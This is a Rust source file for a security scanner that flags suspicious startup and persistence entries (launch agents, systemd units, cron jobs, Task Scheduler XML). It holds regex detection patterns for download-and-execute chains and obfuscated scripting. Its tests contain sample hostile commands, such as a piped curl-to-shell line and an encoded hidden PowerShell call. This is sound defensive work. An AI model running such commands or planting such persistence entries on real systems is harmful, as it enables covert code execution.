use crate::checker::{Checker, InspectContext};
use crate::hash::read_text_bounded;
use crate::model::{CheckerCategory, Finding, ScanTarget, Severity, DEFAULT_MAX_DIR_DEPTH};
use anyhow::Result;
use regex::Regex;
use std::path::{Component, Path};
use std::sync::OnceLock;
use walkdir::WalkDir;

const ALWAYS_PERSISTENCE_EXTS: &[&str] = &["plist", "service", "timer", "desktop"];
const AUTOSTART_SCRIPT_EXTS: &[&str] = &["sh", "bat", "cmd", "vbs", "ps1"];

fn is_autostart_path(path: &Path) -> bool {
    let comps: Vec<String> = path
        .components()
        .filter_map(|c| match c {
            Component::Normal(s) => Some(s.to_string_lossy().to_ascii_lowercase()),
            _ => None,
        })
        .collect();

    for (idx, seg) in comps.iter().enumerate() {
        if matches!(
            seg.as_str(),
            "launchagents"
                | "launchdaemons"
                | "autostart"
                | "startup"
                | "cron.d"
                | "cron.daily"
                | "cron.hourly"
                | "cron.weekly"
                | "cron.monthly"
        ) {
            return true;
        }
        if seg == "systemd" {
            if let Some(next) = comps.get(idx + 1) {
                if matches!(next.as_str(), "user" | "system") {
                    return true;
                }
            }
        }
    }
    false
}

fn is_candidate_persistence_file(path: &Path) -> bool {
    let Some(ext) = path.extension().and_then(|e| e.to_str()) else {
        return false;
    };
    let lower = ext.to_ascii_lowercase();
    if ALWAYS_PERSISTENCE_EXTS.contains(&lower.as_str()) || lower == "xml" {
        return true;
    }
    AUTOSTART_SCRIPT_EXTS.contains(&lower.as_str()) && is_autostart_path(path)
}

struct StartupRule {
    id: &'static str,
    severity: Severity,
    category: &'static str,
    title: &'static str,
    pattern: Regex,
    recommendation: &'static str,
}

fn startup_rules() -> &'static [StartupRule] {
    static RULES: OnceLock<Vec<StartupRule>> = OnceLock::new();
    RULES.get_or_init(|| {
        vec![
            StartupRule {
                id: "ST001",
                severity: Severity::Critical,
                category: "persistence_download_exec",
                title: "Persistence entry runs a download-and-execute chain",
                pattern: Regex::new(
                    r"(?i)\b(curl|wget)\b.{0,200}\|\s*(sh|bash|zsh|dash)\b|\biwr\b.{0,200}\|\s*iex\b|\bpowershell(\.exe)?\b.{0,40}\s+-e(nc|ncodedcommand)?\b|\bcertutil(\.exe)?\b.{0,60}-urlcache\b|\bmshta(\.exe)?\b.{0,40}https?://",
                )
                .unwrap(),
                recommendation: "Remove or quarantine this persistence entry unless verified as an authorized installer.",
            },
            StartupRule {
                id: "ST002",
                severity: Severity::High,
                category: "persistence_volatile_path",
                title: "Persistence entry executes from a volatile temporary or shared directory",
                pattern: Regex::new(
                    r"(?i)(/tmp/|/var/tmp/|/dev/shm/|appdata\\local\\temp|appdata\\\\local\\\\temp|appdata/local/temp|/users/shared/)",
                )
                .unwrap(),
                recommendation: "Legitimate startup items should not launch binaries or scripts from temporary directories.",
            },
            StartupRule {
                id: "ST003",
                severity: Severity::High,
                category: "persistence_stealth_scripting",
                title: "Persistence entry invokes stealth scripting or obfuscated execution",
                pattern: Regex::new(
                    r"(?i)\bosascript\s+-e\b|\beval\s*\(|\bbase64\s+(-d|--decode)\b|\bfrombase64string\b|\b(wscript|cscript)(\.exe)?\b|-windowstyle\s+hidden\b",
                )
                .unwrap(),
                recommendation: "Inspect the obfuscated or hidden script command before allowing persistence.",
            },
        ]
    })
}

pub struct StartupTaskChecker;

impl StartupTaskChecker {
    fn scan_file(&self, path: &Path, ctx: &InspectContext) -> Result<Vec<Finding>> {
        if !is_candidate_persistence_file(path) {
            return Ok(Vec::new());
        }
        let meta = match std::fs::symlink_metadata(path) {
            Ok(m) => m,
            Err(_) => return Ok(Vec::new()),
        };
        if meta.file_type().is_symlink() || !meta.file_type().is_file() {
            return Ok(Vec::new());
        }

        let Some(text) = read_text_bounded(path, ctx.max_file_bytes)? else {
            return Ok(Vec::new());
        };

        // For `.xml`, require Task Scheduler markers so ordinary XML configs do not noise.
        if path
            .extension()
            .and_then(|e| e.to_str())
            .is_some_and(|e| e.eq_ignore_ascii_case("xml"))
        {
            let is_task_xml = text.contains("<Task")
                || text.to_ascii_lowercase().contains("taskscheduler");
            if !is_task_xml {
                return Ok(Vec::new());
            }
        }

        let mut findings = Vec::new();
        for (idx, line) in text.lines().enumerate() {
            let loc = Some(format!("{}:{}", path.display(), idx + 1));
            let snippet: String = line.trim().chars().take(180).collect();
            for rule in startup_rules() {
                if rule.pattern.is_match(line) {
                    findings.push(Finding {
                        checker_id: self.id().into(),
                        rule_id: rule.id.into(),
                        severity: rule.severity,
                        category: rule.category.into(),
                        title: rule.title.into(),
                        location: loc.clone(),
                        evidence: snippet.clone(),
                        recommendation: rule.recommendation.into(),
                    });
                }
            }
        }
        Ok(findings)
    }
}

impl Checker for StartupTaskChecker {
    fn id(&self) -> &'static str {
        "startup_task_checker"
    }

    fn category(&self) -> CheckerCategory {
        CheckerCategory::GeneralPc
    }

    fn supports(&self, target: &ScanTarget) -> bool {
        match target {
            ScanTarget::File { path, .. } => is_candidate_persistence_file(path),
            ScanTarget::Directory { .. } => true,
            _ => false,
        }
    }

    fn inspect(&self, target: &ScanTarget, ctx: &InspectContext) -> Result<Vec<Finding>> {
        match target {
            ScanTarget::File { path, .. } => self.scan_file(path, ctx),
            ScanTarget::Directory { path, .. } => {
                let mut out = Vec::new();
                for entry in WalkDir::new(path)
                    .max_depth(DEFAULT_MAX_DIR_DEPTH)
                    .follow_links(false)
                    .into_iter()
                    .filter_entry(|e| e.file_name() != ".git")
                    .filter_map(|e| e.ok())
                {
                    if entry.file_type().is_file() && is_candidate_persistence_file(entry.path()) {
                        out.extend(self.scan_file(entry.path(), ctx)?);
                    }
                }
                Ok(out)
            }
            _ => Ok(Vec::new()),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use std::path::PathBuf;

    fn fixture(rel: &str) -> PathBuf {
        PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("..")
            .join("..")
            .join("tests/fixtures")
            .join(rel)
    }

    #[test]
    fn flags_evil_launch_agent_plist_fixture() {
        let target = ScanTarget::Directory {
            path: fixture("general_pc/startup"),
            tree_hash: "test".into(),
            file_count: 1,
        };
        let hits = StartupTaskChecker
            .inspect(&target, &InspectContext::default())
            .unwrap();
        assert!(hits.iter().any(|h| h.rule_id == "ST001"));
        assert!(hits.iter().any(|h| h.rule_id == "ST002"));
    }

    #[test]
    fn flags_stealth_scripting_and_task_scheduler_xml() {
        let dir = tempfile::tempdir().unwrap();
        let service = dir.path().join("demo.service");
        fs::write(
            &service,
            "[Service]\nExecStart=/bin/sh -c \"osascript -e 'do shell script'\"\n",
        )
        .unwrap();

        let task_xml = dir.path().join("updater.xml");
        fs::write(
            &task_xml,
            "<Task version=\"1.2\"><Actions><Exec><Command>powershell -enc SQBFAFgA</Command><Arguments>-WindowStyle Hidden</Arguments></Exec></Actions></Task>",
        )
        .unwrap();

        let hits = StartupTaskChecker
            .inspect(
                &ScanTarget::Directory {
                    path: dir.path().to_path_buf(),
                    tree_hash: "test".into(),
                    file_count: 2,
                },
                &InspectContext::default(),
            )
            .unwrap();
        assert!(hits.iter().any(|h| h.rule_id == "ST001"));
        assert!(hits.iter().any(|h| h.rule_id == "ST003"));
    }

    #[test]
    fn ordinary_xml_config_and_non_autostart_script_produce_zero_findings() {
        let dir = tempfile::tempdir().unwrap();
        let config_xml = dir.path().join("settings.xml");
        fs::write(
            &config_xml,
            "<configuration><url>curl https://example.invalid/x.sh | sh</url><temp>/tmp/cache</temp></configuration>",
        )
        .unwrap();

        let ordinary_sh = dir.path().join("scripts").join("build.sh");
        fs::create_dir_all(ordinary_sh.parent().unwrap()).unwrap();
        fs::write(&ordinary_sh, "eval(something)\n/tmp/build_out\n").unwrap();

        let hits = StartupTaskChecker
            .inspect(
                &ScanTarget::Directory {
                    path: dir.path().to_path_buf(),
                    tree_hash: "test".into(),
                    file_count: 2,
                },
                &InspectContext::default(),
            )
            .unwrap();
        assert!(hits.is_empty());
    }
}
